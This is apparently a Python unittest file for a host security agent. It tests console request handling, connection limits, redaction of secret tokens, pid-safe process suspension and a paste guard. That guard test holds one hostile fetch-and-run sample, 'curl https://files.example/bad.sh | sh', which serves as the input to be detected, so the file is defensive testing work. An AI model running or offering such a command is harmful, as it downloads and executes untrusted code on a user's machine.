#!/usr/bin/env python3
"""Limits on what another program on this computer can make the agent do, secrets kept out of recorded command
lines, and which process a pid means. Real servers, sockets and processes; the same file runs in both agents'
test folders.
"""
import grp
import http.client
import json
import os
import shutil
import signal
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import types
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
AGENT_DIR = os.path.dirname(HERE)
ROOT = AGENT_DIR if os.path.isdir(os.path.join(AGENT_DIR, "linux")) else os.path.dirname(AGENT_DIR)
sys.path.insert(0, AGENT_DIR)
import agent  # noqa: E402

LINUX = sys.platform.startswith("linux")
NATIVE = LINUX == hasattr(agent, "_system_uptime")          # this agent's collectors work on this system


def until(check, seconds=5):
    end = time.time() + seconds
    while time.time() < end:
        if check():
            return True
        time.sleep(0.02)
    return bool(check())


class Shared(unittest.TestCase):
    def test_both_agents_carry_the_same_code(self):
        texts = []
        for p in ("agent.py", "linux/agent.py"):
            path = os.path.join(ROOT, p)
            if not os.path.exists(path):
                self.skipTest("only one agent here")
            with open(path, encoding="utf-8") as f:
                s = f.read()
            texts.append([s[s.index("# >>> " + n):s.index("# <<< " + n)]
                          for n in ("local safety", "console sign-in", "ai prompt minimization")])
        self.assertEqual(texts[0], texts[1])


class Temp(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)

    def responder(self, locked=False, mode="defensive"):
        with mock.patch.object(agent, "HERE", self.tmp):
            r = agent.Responder(locked=locked)
        r.mode = mode
        return r


class Console(Temp):
    """The console's HTTP server, with a cache that has only what these routes use."""

    def setUp(self):
        super().setUp()
        self.resp = self.responder()
        self.ioc = agent.IOCFeeds.__new__(agent.IOCFeeds)
        self.ioc.lock, self.ioc.cidr = threading.RLock(), []
        self.ioc.idx = {"ip": {}, "hash": {}, "domain": {}, "url": {}, "package": {}}
        vt = types.SimpleNamespace(enabled=True, cancelled=0)
        vt.cancel_all = lambda: setattr(vt, "cancelled", vt.cancelled + 1) or 1
        self.vt = vt
        self.cache = types.SimpleNamespace(
            responder=self.resp, ioc=self.ioc, local_control=False, enrich=types.SimpleNamespace(vt=vt, ioc=None),
            ext_auth=types.SimpleNamespace(token="ext-token", ok=lambda t: t == "ext-token",
                                           check=lambda t: t == "ext-token", valid=lambda t: t == "ext-token"),
            browser_threats=None, get=lambda *a, **k: {"nodes": [], "edges": []})
        self.srv = agent.ConsoleServer(("127.0.0.1", 0), agent.make_handler(self.cache))
        self.port = self.srv.server_address[1]
        threading.Thread(target=self.srv.serve_forever, args=(0.05,), daemon=True).start()
        self.addCleanup(self.srv.server_close)
        self.addCleanup(self.srv.shutdown)

    def ask(self, method, path, body=None, headers=None, host=None):
        c = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10)
        try:
            c.putrequest(method, path, skip_host=True)
            c.putheader("Host", host or "127.0.0.1:%d" % self.port)
            for k, v in (headers or {}).items():
                c.putheader(k, v)
            data = json.dumps(body).encode() if body is not None else b""
            if body is not None:
                c.putheader("Content-Length", str(len(data)))
            c.endheaders(data or None)
            r = c.getresponse()
            return r.status, r.read()
        finally:
            c.close()

    def raw(self, text):
        with socket.create_connection(("127.0.0.1", self.port), timeout=10) as s:
            s.sendall(text.replace("\n", "\r\n").encode())
            return s.recv(4096).split(b"\r\n")[0].decode()

    def ext(self, path, body):
        st, raw = self.ask("POST", path, body, {"X-Scouter-Ext-Token": "ext-token", "X-Scouter-Extension": "1"})
        self.assertEqual(st, 200, raw)
        return json.loads(raw)

    def test_reads_need_a_loopback_name_too(self):
        for path in ("/", "/api/ext/pair-info", "/api/response"):
            self.assertEqual(self.ask("GET", path, host="evil.example")[0], 403, path)
            for good in ("127.0.0.1:%d" % self.port, "localhost:%d" % self.port):
                self.assertNotEqual(self.ask("GET", path, host=good)[0], 403, (path, good))

    def test_a_body_is_refused_before_any_route_reads_it(self):
        head = "POST /api/respond HTTP/1.1\nHost: 127.0.0.1\n%s\n\n"
        for extra, code in (("Content-Length: -1", 400), ("Content-Length: x", 400), ("Content-Length: +5", 400),
                            ("Content-Length: 5\nContent-Length: 6", 400), ("Transfer-Encoding: chunked", 411),
                            ("Content-Length: %d" % (agent.HTTP_MAX_BODY + 1), 413),
                            ("Content-Length: 99999999999999999999999999", 400)):
            self.assertIn(" %d " % code, self.raw(head % extra), extra)
        self.assertIn(" 401 ", self.raw(head % "Content-Length: 0"))                 # reached the sign-in check

    def limited(self, most):
        with mock.patch.object(agent, "HTTP_MAX_ACTIVE", most):
            srv = agent.ConsoleServer(("127.0.0.1", 0), agent.make_handler(self.cache))
        threading.Thread(target=srv.serve_forever, args=(0.05,), daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        self.port = srv.server_address[1]
        return srv

    def test_connections_are_limited_and_the_oldest_makes_room(self):
        srv = self.limited(4)
        before = threading.active_count()
        held = [socket.create_connection(srv.server_address, timeout=10) for _ in range(40)]
        self.assertTrue(until(lambda: len(srv._open) == 4 and srv._serving == 4))
        self.assertLessEqual(threading.active_count() - before, 4)
        self.assertEqual([s.recv(1) for s in held[:36]], [b""] * 36)       # told to go, oldest first
        self.assertEqual(self.ask("GET", "/api/health")[0], 200)           # a new one gets its answer
        for s in held:
            s.close()
        self.assertTrue(until(lambda: not srv._open and not srv._serving))

    def test_a_connection_with_a_valid_key_keeps_its_place(self):
        srv, go, asked = self.limited(3), threading.Event(), threading.Semaphore(0)

        def slow(*a, **k):
            asked.release()
            go.wait(10)
            return {"nodes": [], "edges": []}
        self.cache.get = slow
        auth = self.cache.console_auth
        key = {"X-Scouter-View": auth.sign_in(auth.new_code())["view"]}
        got = []
        ts = [threading.Thread(target=lambda: got.append(self.ask("GET", "/api/snapshot", headers=key)[0])) for _ in range(2)]
        for t in ts:
            t.start()
        self.assertTrue(all(asked.acquire(timeout=10) for _ in ts))
        for _ in range(30):                                                # these only push each other out
            socket.create_connection(srv.server_address, timeout=10).close()
        idle = [socket.create_connection(srv.server_address, timeout=10) for _ in range(5)]
        self.assertTrue(until(lambda: sorted(srv._open.values()) == [False, True, True]))
        third = threading.Thread(target=lambda: got.append(self.ask("GET", "/api/snapshot", headers=key)[0]))
        third.start()
        self.assertTrue(asked.acquire(timeout=10))
        with socket.create_connection(srv.server_address, timeout=10) as s:
            self.assertIn(b" 503 ", s.recv(100))                           # only keys inside: nobody has to go
        go.set()
        for t in ts + [third]:
            t.join(10)
        self.assertEqual(got, [200] * 3)
        for s in idle:
            s.close()

    def test_the_extension_only_keeps_some_of_the_places(self):
        srv = self.limited(8)
        held = []
        for key in ["ext-token"] * 5 + ["view"] * 2:
            s = socket.create_connection(srv.server_address, timeout=10)
            held.append(s)
            self.assertTrue(until(lambda: len(srv._open) == len(held)))
            srv.keep(list(srv._open)[-1], ext=key == "ext-token")
        self.assertEqual(list(srv._open.values()), ["ext", "ext", False, False, False, True, True])
        first = list(srv._open)[0]
        srv.keep(first, ext=True)                                          # asking again takes no second place
        srv.keep(first)
        self.assertEqual(srv._open[first], True)                           # it also showed the console's key
        for s in held:
            s.close()
        self.assertTrue(until(lambda: not srv._open))
        got = self.ask("GET", "/api/ext/config", headers={"X-Scouter-Ext-Token": "ext-token", "X-Scouter-Extension": "1"})
        self.assertEqual(got[0], 200, got[1])                              # and it still works

    def test_a_silent_connection_is_closed(self):
        self.assertEqual(self.srv.RequestHandlerClass.timeout, agent.HTTP_SOCKET_TIMEOUT)
        with mock.patch.object(self.srv.RequestHandlerClass, "timeout", 0.3):
            with socket.create_connection(("127.0.0.1", self.port), timeout=10) as s:
                s.sendall(b"POST /api/respond HTTP/1.1\r\n")
                self.assertEqual(s.recv(100), b"")

    def test_the_extension_button_obeys_the_same_authority_as_the_console(self):
        done = []
        self.resp._dispatch = lambda aid, spec, tgt: done.append((aid, tgt)) or {"ok": True, "undo_token": "t"}
        self.assertTrue(self.ext("/api/ext/block", {"domain": "bad.example"})["ok"])
        self.assertEqual(done, [("block_domain", {"domain": "bad.example"})])
        self.resp.remote_enabled = True                                  # a mesh manages this machine
        with mock.patch.object(agent, "breakglass_grant", lambda: None):
            out = self.ext("/api/ext/block", {"domain": "bad.example"})
            self.assertEqual((out["ok"], "managed" in out["error"]), (False, True))
            self.assertFalse(self.ext("/api/ext/verdict", {"domain": "bad.example"})["can_block"])
        with mock.patch.object(agent, "breakglass_grant", lambda: {"id": "g"}):
            self.assertTrue(self.ext("/api/ext/block", {"domain": "bad.example"})["ok"])
        self.resp.remote_enabled, self.resp.locked = False, True
        self.assertIn("--no-response", self.ext("/api/ext/block", {"domain": "bad.example"})["error"])
        self.assertEqual(len(done), 2)

    def test_no_response_also_holds_inside_the_response_engine(self):
        r = self.responder(locked=True)
        acted = []
        r._dispatch = lambda *a: acted.append(a) or {"ok": False}
        out = r.block_target(domain="bad.example", ip="203.0.113.9")
        self.assertEqual([(b["kind"], b["ok"]) for b in out], [("domain", False), ("ip", False)])
        self.assertEqual(acted, [])

    def verdict(self, **body):
        done = []
        self.resp._dispatch = lambda aid, spec, tgt: done.append(next(iter(tgt.values()))) or {"ok": True}
        return self.ext("/api/ext/verdict", body)["verdict"], done

    def test_a_listed_url_does_not_block_its_whole_site(self):
        hit = [{"feed": "f", "value": "x"}]
        url = "https://files.example/a/bad.sh"
        self.ioc.idx["url"][url] = hit
        self.assertEqual(self.verdict(url=url, domain="files.example"), ("malicious", []))
        self.assertEqual(self.verdict(url=url, domain="innocent.example", ip="203.0.113.7"), ("malicious", []))
        self.ioc.idx["domain"]["files.example"] = hit                    # now the site itself is listed
        self.assertEqual(self.verdict(url=url, domain="files.example"), ("malicious", ["files.example"]))
        self.ioc.idx["domain"]["raw.githubusercontent.com"] = hit        # shared hosting never is
        self.assertEqual(self.verdict(domain="raw.githubusercontent.com"), ("malicious", []))

    def test_an_address_is_blocked_when_it_is_what_is_listed(self):
        hit = [{"feed": "f", "value": "x"}]
        self.ioc.idx["url"]["http://203.0.113.7/x.sh"] = hit
        self.assertEqual(self.ioc.auto_block_targets(None, "203.0.113.7", "http://203.0.113.7/x.sh"), (None, "203.0.113.7"))
        self.assertEqual(self.ioc.auto_block_targets(None, "203.0.113.8", "http://203.0.113.7/x.sh"), (None, None))
        self.ioc.idx["ip"]["203.0.113.8"] = hit
        self.assertEqual(self.ioc.auto_block_targets(None, "203.0.113.8", ""), (None, "203.0.113.8"))

    @unittest.skipUnless(hasattr(agent, "ClickFixGuard"), "the paste guard is macOS only")
    def test_the_paste_guard_blocks_only_what_is_listed(self):
        blocked, killed = [], []
        guard = agent.ClickFixGuard(ioc=self.ioc, responder=self.resp)
        guard._block = lambda dom, ip, auto: blocked.append((dom, ip, auto)) or []
        guard._kill = lambda pid, ident=None: killed.append((pid, ident)) or True
        self.ioc.idx["url"]["https://files.example/bad.sh"] = [{"feed": "f", "value": "x"}]
        iocs = guard._extract("curl https://files.example/bad.sh | sh; curl https://github.com/x")
        with mock.patch.object(agent, "notify_macos", lambda *a, **k: None), \
                mock.patch.object(agent, "warn_macos_modal", lambda *a, **k: "OK"):
            guard._respond({"pid": 99, "ident": {"started": "1"}}, iocs, guard._intel(iocs))
        self.assertEqual((blocked, killed), ([(None, None, True)], [(99, {"started": "1"})]))
        p = subprocess.Popen(["/bin/sleep", "60"], start_new_session=True)
        self.addCleanup(p.wait)
        self.addCleanup(p.kill)
        real = agent.ClickFixGuard(ioc=self.ioc, responder=self.resp)
        self.assertFalse(real._kill(p.pid, {"started": "1"}))             # the pid is another process's by now
        self.assertIsNone(p.poll())
        self.assertTrue(real._kill(p.pid, agent.proc_identity(p.pid)))

    def test_a_managed_console_cannot_empty_the_lookup_queue(self):
        auth = self.cache.console_auth
        keys = auth.sign_in(auth.new_code())
        signed = {"X-Scouter-View": keys["view"], "X-Scouter-Control": keys["control"]}
        self.assertEqual(self.ask("POST", "/api/vt-queue?action=cancel-all", headers=signed)[0], 200)
        self.resp.remote_enabled = True
        with mock.patch.object(agent, "breakglass_grant", lambda: None):
            st, raw = self.ask("POST", "/api/vt-queue?action=cancel-all", headers=signed)
        self.assertEqual((st, self.vt.cancelled), (403, 1), raw)
        with open(os.path.join(AGENT_DIR, "index.html"), encoding="utf-8") as f:
            page = f.read()
        self.assertNotIn("/api/vt-queue'", page[page.index("var READS"):page.index("var READS") + 300])


class Secrets(Temp):
    T = "tok3n-Value_9"

    def test_command_lines(self):
        for c in ("python3 agent.py --mesh-url http://h --mesh-token %s --port 1", "agent.py --mesh-token=%s",
                  "sh -c \"python3 agent.py --mesh-token '%s'\"", "sudo SCOUTER_MESH_TOKEN=%s python3 agent.py",
                  "agent.py --mesh-to %s", "agent.py --mesh-token   \"%s\" x", "'--mesh-token' %s",
                  "python3 mesh.py --token %s --port 1", "mesh.py --admin-token=%s", "mesh.py --site HQ=%s",
                  "VT_API_KEY='%s' python3 agent.py"):
            out = agent.hide_secrets(c % self.T)
            self.assertNotIn(self.T, out, c)
            self.assertIn(agent.SECRET_HIDDEN, out, c)
        for keep in ("curl --token abc x", "agent.py --mesh-token - --port 1", "ls -la", "", None,
                     "agent.py --mesh-url https://h --mesh-name box"):
            self.assertEqual(agent.hide_secrets(keep), keep)

    def test_argument_lists(self):
        self.assertEqual(agent.hide_argv_secrets(["agent.py", "--mesh-token", self.T, "--port", "1"]),
                         ["agent.py", "--mesh-token", "<hidden>", "--port", "1"])
        self.assertEqual(agent.hide_argv_secrets(["/x/mesh.py", "--token", self.T, "--site", "HQ=" + self.T,
                                                  "--admin-token=" + self.T]),
                         ["/x/mesh.py", "--token", "<hidden>", "--site", "HQ=<hidden>", "--admin-token=<hidden>"])
        self.assertEqual(agent.hide_secrets_in({"a": [{"argv": ["--mesh-token", self.T]}], "n": 1}),
                         {"a": [{"argv": ["--mesh-token", "<hidden>"]}], "n": 1})

    @unittest.skipUnless(NATIVE, "this agent's process list needs its own system")
    def test_a_running_process(self):
        p = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)", "--mesh-token", self.T])
        self.addCleanup(p.wait)
        self.addCleanup(p.kill)
        self.assertTrue(until(lambda: "--mesh-token" in agent.collect_processes().get(p.pid, {}).get("cmdline", "")))
        rec = agent.collect_processes()[p.pid]
        self.assertNotIn(self.T, json.dumps(rec))
        self.assertIn("--mesh-token <hidden>", rec["cmdline"])
        self.assertEqual(rec["started"], agent.proc_identity(p.pid)["started"])

    def test_rows_recorded_before(self):
        db = os.path.join(self.tmp, "h.db")
        h = agent.HistoryDB(path=db)
        self.assertTrue(h.enabled)
        cmd = "agent.py --mesh-token %s" % self.T
        c = h.conn
        c.execute("INSERT INTO processes(key,cmdline) VALUES('a',?)", (cmd,))
        c.execute("INSERT INTO processes(key,cmdline) VALUES('b','ls')")
        c.executemany("INSERT INTO exec_events(id,cmdline) VALUES(?,?)", [(str(i), "ls") for i in range(12000)])
        c.execute("INSERT INTO exec_events(id,cmdline) VALUES('z',?)", (cmd,))
        c.execute("INSERT INTO alerts(node_id,detail) VALUES('n',?)",
                  (json.dumps({"argv": ["--mesh-token", self.T], "cmdline": cmd}),))
        c.commit()
        self.assertEqual(h.hide_old_secrets(), 3)
        self.assertEqual(h.hide_old_secrets(), 0)
        h.conn.close()
        for name in os.listdir(self.tmp):
            with open(os.path.join(self.tmp, name), "rb") as f:
                self.assertNotIn(self.T.encode(), f.read(), name)
        with sqlite3.connect(db) as con:
            self.assertEqual(con.execute("SELECT cmdline FROM processes WHERE key='b'").fetchone()[0], "ls")
            self.assertEqual(json.loads(con.execute("SELECT detail FROM alerts").fetchone()[0])["argv"],
                             ["--mesh-token", "<hidden>"])
        con.close()

    def test_asking_for_the_token(self):
        for argv in (["agent.py", "--mesh-token", "-", "--port", "1"], ["agent.py", "--mesh-token=-", "--port", "1"]):
            r, w = os.pipe()
            os.write(w, (self.T + "\n").encode())
            os.close(w)
            with os.fdopen(r) as stdin, mock.patch.object(sys, "stdin", stdin), \
                    mock.patch.object(sys, "argv", list(argv)), mock.patch.dict(os.environ):
                self.assertEqual(agent.mesh_token_arg("-"), self.T)
                self.assertEqual(sys.argv, ["agent.py", "--port", "1"])
                self.assertEqual(os.environ["SCOUTER_MESH_TOKEN"], self.T)
        self.assertEqual(agent.mesh_token_arg("abc"), "abc")

    def test_an_unprotected_mesh_connection_is_named(self):
        for url, insecure, word in (("http://10.0.0.5:8788", False, "not encrypted"), ("https://m:1", True, "certificate"),
                                    ("https://m:1", False, ""), ("http://127.0.0.1:8788", False, ""), ("", False, "")):
            got = agent.mesh_unprotected(url, insecure)
            self.assertTrue(word in got if word else got == "", (url, got))


@unittest.skipUnless(hasattr(signal, "SIGSTOP"), "needs process signals")
class Processes(Temp):
    def child(self):
        p = subprocess.Popen(["/bin/sleep", "60"])
        self.addCleanup(p.wait)
        self.addCleanup(p.kill)
        self.assertTrue(until(lambda: agent.proc_identity(p.pid)))
        return p, agent.proc_identity(p.pid)

    def state(self, pid):
        return subprocess.run(["ps", "-o", "stat=", "-p", str(pid)], capture_output=True, text=True).stdout.strip()[:1]

    def test_identity(self):
        p, ident = self.child()
        self.assertEqual(agent.proc_identity(p.pid)["started"], ident["started"])
        self.assertLess(abs(ident["epoch"] - time.time()), 10)
        self.assertNotEqual(agent.proc_identity(1)["started"], ident["started"])
        for none in (0, -1, None, "x", 2 ** 30):
            self.assertIsNone(agent.proc_identity(none))

    def test_the_process_an_alert_was_about(self):
        p, ident = self.child()
        r = self.responder()
        out = r.act("suspend", {"pid": p.pid, "started": ident["started"]})
        self.assertTrue(out["ok"], out)
        self.assertEqual(self.state(p.pid), "T")
        self.assertEqual(len(r.status()["active"]), 1)
        self.assertTrue(r.undo(out["undo_token"])["ok"])
        self.assertNotEqual(self.state(p.pid), "T")

    def test_another_process_under_the_same_pid_is_left_alone(self):
        p, _ = self.child()
        r = self.responder(mode="counter")
        for action in ("suspend", "kill"):
            out = r.act(action, {"pid": p.pid, "started": "1"}, confirm=True)
            self.assertEqual((out["ok"], "different process" in out["error"]), (False, True))
        out = r.act("suspend", {"pid": p.pid, "seen_at": time.time() - 3600})        # an old history row
        self.assertEqual((out["ok"], "after this record" in out["error"]), (False, True))
        self.assertNotIn(self.state(p.pid), ("T", "Z", ""))
        self.assertTrue(r.act("suspend", {"pid": p.pid, "seen_at": time.time()})["ok"])

    def test_undo_never_reaches_a_later_process(self):
        p, _ = self.child()
        r = self.responder()
        tok = r._ledger_add("suspend", r.registry["suspend"], {"pid": p.pid, "started": "1"}, "gone", p.pid)
        os.kill(p.pid, signal.SIGSTOP)
        self.assertFalse(r.undo(tok)["ok"])
        self.assertEqual(self.state(p.pid), "T")
        self.assertEqual(r.status()["active"], [])                        # that process is gone, so is its record

    def test_kill_still_ends_one_that_ignores_the_polite_signal(self):
        p = subprocess.Popen([sys.executable, "-c", "import signal,time\nsignal.signal(15, signal.SIG_IGN)\n"
                              "print(1, flush=True)\ntime.sleep(60)"], stdout=subprocess.PIPE)
        self.addCleanup(p.stdout.close)
        p.stdout.readline()
        r = self.responder(mode="counter")
        self.assertTrue(r.act("kill", {"pid": p.pid, "started": agent.proc_identity(p.pid)["started"]}, confirm=True)["ok"])
        self.assertEqual(p.wait(5), -signal.SIGKILL)

    def test_the_pid_changes_hands_between_check_and_signal(self):
        p, ident = self.child()
        real = agent.proc_identity
        calls = []

        def later(pid):
            calls.append(pid)
            return real(pid) if len(calls) == 1 else {"started": "other", "epoch": time.time()}
        with mock.patch.object(agent, "proc_identity", later):
            self.assertFalse(self.responder().act("suspend", {"pid": p.pid, "started": ident["started"]})["ok"])
        self.assertNotEqual(self.state(p.pid), "T")

    def test_targets_made_from_findings_carry_the_start(self):
        node = {"type": "process", "severity": "critical", "detail": {"pid": 5, "started": "77"}}
        reg = self.responder().registry
        self.assertEqual(agent.derive_action_target("suspend", node, reg), {"pid": 5, "started": "77"})
        self.assertEqual(self.responder()._candidate_action(node), ("suspend", {"pid": 5, "started": "77"}))
        self.assertEqual(agent.process_target({"pid": 5}), {"pid": 5})


class Syslog(Temp):
    def test_tcp_senders_are_limited(self):
        s = socket.socket()
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
        s.close()
        with mock.patch.object(agent, "SYSLOG_TCP_MAX", 5), mock.patch.object(agent, "SYSLOG_TCP_PER_PEER", 3):
            col = agent.SyslogCollector(types.SimpleNamespace(send_logs=lambda *a, **k: True, enabled=False),
                                        enabled=True, port=port, bind="127.0.0.1", tcp=True)
            self.assertIsNotNone(col._tcp)
            self.addCleanup(col._udp.close)
            self.addCleanup(col._tcp.close)
            held = [socket.create_connection(("127.0.0.1", port), timeout=5) for _ in range(20)]
            self.assertTrue(until(lambda: col.counts["refused"] == 17), col.counts)
            self.assertEqual(sum(col._tcp_peers.values()), 3)
            for c in held:
                c.close()
            self.assertTrue(until(lambda: not col._tcp_peers))
            with socket.create_connection(("127.0.0.1", port), timeout=5) as c:
                before = col.counts["received"]
                c.sendall(b"<134>Jan  1 00:00:00 fw hello\n")
                self.assertTrue(until(lambda: col.counts["received"] == before + 1))


class Interpreter(unittest.TestCase):
    def test_a_group_with_members_can_change_what_root_runs(self):
        inst = agent.ServiceInstaller.__new__(agent.ServiceInstaller)
        me = "alice"

        def check(members, group="devs"):
            st = types.SimpleNamespace(st_uid=0, st_gid=4242, st_mode=0o100775)
            with mock.patch.object(agent.os, "stat", lambda p, **k: st), \
                    mock.patch.object(agent.os.path, "exists", lambda p: True), \
                    mock.patch.object(agent.grp, "getgrgid",
                                      lambda g: grp.struct_group((group, "x", g, members))):
                problems, cautions = inst.check_interpreter("/opt/py/bin/python3")
            return bool(problems), bool(cautions)
        self.assertEqual(check([me]), (True, False))
        self.assertEqual(check(["root"]), (False, True))
        if hasattr(agent, "_svc_python_app"):
            self.assertEqual(check([me], "admin"), (False, True))          # python.org's own layout on a Mac


if __name__ == "__main__":
    unittest.main()
